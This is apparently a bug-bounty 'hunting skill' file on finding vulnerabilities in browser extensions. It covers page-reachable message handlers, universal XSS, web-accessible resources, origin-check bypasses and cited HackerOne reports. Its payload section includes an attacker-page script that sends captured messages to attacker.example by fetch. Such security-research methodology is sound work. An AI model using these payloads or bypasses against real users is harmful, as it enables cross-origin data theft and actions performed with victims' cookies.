---
name: hunt-browser-extension
description: Hunting skill for browser extensions (Chrome MV2/MV3, Firefox WebExtensions) — page-reachable message handlers (window.postMessage listeners in content scripts, externally_connectable, onMessageExternal) that forward commands to the privileged background without origin checks, universal XSS from content scripts inserting page or API data with innerHTML, web_accessible_resources and extension pages framed or navigated from the web, parsing differences between extension and site, autofill in frames, fingerprinting, and background fetches with the user's cookies. Includes CRX unpacking and a manifest-first review. Built from 16 cited HackerOne reports plus the extension platform security model (thin disclosed data).
sources: hackerone_public, kb_corpus, chrome_extension_docs
report_count: 16
---

## Crown Jewel Targets

Extensions with **broad host permissions** (`<all_urls>`, `*://*/*`) and features that
act for the user: password managers, security and antivirus helpers, writing assistants,
wallets, developer tools, enterprise SSO helpers. Any bug there is a **universal**
attacker: every website the victim visits can use it.

## Attack Surface Signals

`manifest.json`:
- `permissions` / `host_permissions` breadth; `cookies`, `tabs`, `scripting`,
  `webRequest`, `nativeMessaging`, `downloads`, `management`.
- `content_scripts.matches` and `all_frames`.
- `externally_connectable.matches` (which web origins may message the extension).
- `web_accessible_resources` (which extension files any page can load or frame).
- `content_security_policy` relaxations (`unsafe-eval`, remote script hosts in MV2).

Code:
- `window.addEventListener('message', …)` in content scripts;
  `chrome.runtime.onMessageExternal`; `chrome.runtime.onMessage` handlers that act on
  `request.url`/`request.cmd`.
- `innerHTML`, `insertAdjacentHTML`, jQuery `.html()` with page or API data.
- Background `fetch` with `credentials: 'include'` to URLs from messages.
- `nativeMessaging` hosts receiving data from pages.

## Step-by-Step Hunting Methodology

1. **Get the source.** Download the CRX/XPI (store ID → CRX URL, or copy from the profile
   directory) and unzip it; prettify minified scripts.
2. **Read the manifest first.** Note permissions, matches, externally connectable origins
   and web-accessible resources.
3. **Trace message flow.** For each content-script `message` listener: does it check
   `event.origin` and `event.source`? What does it forward to the background? For each
   background handler: what privileged action does each command perform?
4. **Call it from the web.** Host a page that posts each command
   (`window.postMessage({cmd:'…'}, '*')`) and, if `externally_connectable` matches a domain
   you can control or XSS, use `chrome.runtime.sendMessage(EXT_ID, …)`.
5. **Universal XSS.** Find content-script sinks fed by page content (the DOM it reads) or
   by API responses; place payloads on a page you host and on content you control on
   popular sites.
6. **Web-accessible resources.** Load or frame each exposed page with crafted parameters;
   check whether it acts on URL parameters or `postMessage`.
7. **Autofill and UI.** Forms inside cross-origin iframes, invisible forms, origin
   confusion during autofill.
8. **Native messaging.** If present, what reaches the native host from the page.
9. **Prove on your own test profile** with the published extension version.

## Payload & Detection Patterns

```html
<!-- attacker page -->
<script>
  window.postMessage({ type: 'OPEN_URL', url: 'https://attacker.example' }, '*');
  window.postMessage({ cmd: 'fetch', url: 'https://mail.example/api/inbox' }, '*');
  window.addEventListener('message', e => fetch('https://attacker.example/r', {method:'POST', body: JSON.stringify(e.data)}));
</script>
```

```bash
unzip -o ext.crx -d ext 2>/dev/null; jq '{permissions,host_permissions,content_scripts,externally_connectable,web_accessible_resources}' ext/manifest.json
grep -rnE "addEventListener\(['\"]message|onMessageExternal|innerHTML|insertAdjacentHTML|\.html\(" ext --include=*.js | grep -v node_modules
```

## Common Root Causes

- Content scripts treating `postMessage` from the page as trusted.
- Background handlers that perform generic actions (`fetch(anyUrl)`, `open(anyUrl)`,
  `executeScript(anyCode)`).
- DOM insertion with `innerHTML` in content scripts.
- Over-broad `externally_connectable` and `web_accessible_resources`.

## Bypass Techniques

- Origin check with `indexOf`/`endsWith` → crafted domains.
- Messages accepted only from a trusted domain → XSS or open redirect on that domain, or
  user-generated content hosted there.
- MV3 CSP blocks inline script in extension pages → the content script's sink runs in the
  page origin instead.

## Gate 0 Validation

1. Extension name, store version and browser.
2. A hosted PoC page triggering the bug in a clean test profile.
3. The privileged effect: cross-origin data read, action as the user, script in another
   origin.
4. No real users targeted; vendor disclosure path (the extension vendor's program, not the
   browser's, unless the browser bundles it).

## Real Impact Examples

### Scenario A: page-callable commands
A writing-assistant extension accepted commands from any page; one opened arbitrary tabs
and another made requests with the user's cookies (<https://hackerone.com/reports/389076>,
<https://hackerone.com/reports/389108>).

### Scenario B: universal XSS from a content script
An identity extension inserted unsanitized data into pages, giving script execution in
any site the user visited (<https://hackerone.com/reports/232432>).

## Related Skills & Chains

- `hunt-dom` — postMessage and DOM sinks in general.
- `hunt-xss` — payloads for the content-script sink.
- `hunt-electron-desktop` — privileged renderers on desktop.
- `hunt-csrf` — background requests with the user's cookies.
